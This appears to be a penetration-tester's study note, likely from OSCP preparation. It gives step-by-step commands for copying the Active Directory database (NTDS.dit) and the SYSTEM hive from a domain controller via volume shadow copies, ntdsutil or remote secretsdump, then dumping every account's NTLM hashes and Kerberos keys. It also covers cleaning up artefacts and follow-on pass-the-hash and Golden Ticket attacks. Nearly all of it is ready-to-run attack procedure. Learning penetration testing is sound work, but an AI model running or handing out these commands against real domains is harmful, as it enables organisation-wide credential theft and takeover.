# Shadow Copies

## When

You have **Domain Admin** (or local admin on the DC) and need the hashes of every account in the domain, without running DCSync.

## Goal

Copy `NTDS.dit` and the `SYSTEM` hive out of the DC, then extract the hashes offline.

## How it works

`NTDS.dit` is the AD database and it is locked by the running service: you cannot copy it directly. **Volume Shadow Copy Service (VSS)** creates a point-in-time snapshot of the volume, and from the snapshot the file can be copied.

```text
VSS snapshot  →  copy ntds.dit + SYSTEM  →  parse offline
```

> You need `SYSTEM` because the boot key in that hive decrypts the hashes inside `NTDS.dit`. Without it, `secretsdump` cannot read the database.

### Requirements

```text
Domain Admin, or local admin on the DC
Access to the DC (SMB or an interactive session)
Enough free space on C: for the copy
```

## Method 1 — vshadow (from the DC)

```cmd
vshadow.exe -nw -p C:
```

> `-nw` disables writers, `-p` makes the snapshot persistent. The output prints the **shadow copy device name**, e.g. `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1`.

```cmd
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Windows\Temp\ntds.dit
```

> Run it from `cmd.exe`, not PowerShell: `copy` handles the `\\?\` path, `Copy-Item` often does not.

```cmd
reg.exe save hklm\system C:\Windows\Temp\system.bak
```

> Saves the SYSTEM hive. `reg save` works while the hive is in use.

### Clean up

```cmd
vshadow.exe -ds=1
```

> Deletes the snapshot by ID. Leaving it behind is a change to the DC and an artefact.

## Method 2 — diskshadow (built-in)

Create a script, `shadow.txt`:

```text
set context persistent nowriters
add volume C: alias mydrive
create
expose %mydrive% Z:
```

```cmd
diskshadow /s shadow.txt
```

> Exposes the snapshot as drive `Z:`. Then copy from it:

```cmd
copy Z:\Windows\NTDS\ntds.dit C:\Windows\Temp\ntds.dit
reg.exe save hklm\system C:\Windows\Temp\system.bak
```

```cmd
diskshadow /s cleanup.txt
```

> `cleanup.txt` contains `delete shadows all`. `diskshadow` is present on every Windows Server, so it works when `vshadow` is not available.

## Method 3 — ntdsutil (built-in)

```cmd
ntdsutil "ac i ntds" "ifm" "create full C:\Windows\Temp\ifm" q q
```

> `ifm` = install from media. It writes `Active Directory\ntds.dit` and `registry\SYSTEM` (plus SECURITY) into the target folder. No snapshot to clean up: `ntdsutil` handles it.

```text
C:\Windows\Temp\ifm\Active Directory\ntds.dit
C:\Windows\Temp\ifm\registry\SYSTEM
```

## Extract the hashes

```shell
impacket-secretsdump -ntds ntds.dit -system system.bak LOCAL
```

> Parses the files on Kali. Output: NTLM hashes and Kerberos keys for every account, plus the domain SID.

```shell
impacket-secretsdump -ntds ntds.dit -system system.bak LOCAL -outputfile hashes.txt
```

> Writes the result to a file instead of the console.

```shell
impacket-secretsdump -ntds ntds.dit -system system.bak LOCAL -just-dc-user krbtgt
```

> Only `krbtgt`, if that is all you need for a [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]].

## Method 4 — remote, no copy

```shell
impacket-secretsdump -use-vss -just-dc <domain>/<admin>:'<pass>'@<dc-ip>
```

> `secretsdump` creates the snapshot, copies the files and parses them, all over SMB. Nothing to clean up manually.

> This is DCSync with extra steps: if the account has replication rights, plain `-just-dc` is faster. Use `-use-vss` when you have local admin on the DC but not DCSync rights.

## Which method

| Situation | Use |
| --- | --- |
| Interactive session on the DC | `vshadow` or `diskshadow` |
| `vshadow` not present | `diskshadow` |
| Want no snapshot to clean up | `ntdsutil ifm` |
| Only SMB, no shell | `secretsdump -use-vss` |
| Have DCSync rights | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]] — simpler |

## Common mistakes

```text
copy fails on ntds.dit          → you are copying the live file, not the snapshot
secretsdump: "Unable to read"   → SYSTEM hive missing or from another machine
Access denied                   → not Domain Admin, or not local admin on the DC
Snapshot left behind            → delete it with vshadow -ds or diskshadow
No space on C:                  → ntds.dit can be several GB
```

## Next

| Finding | Go to |
| --- | --- |
| `krbtgt` hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Administrator hash | `impacket-wmiexec -hashes :<hash> <domain>/administrator@<dc-ip>` |
| Other hashes | pass-the-hash on every host |
| Need a single account | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync|DCSync]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
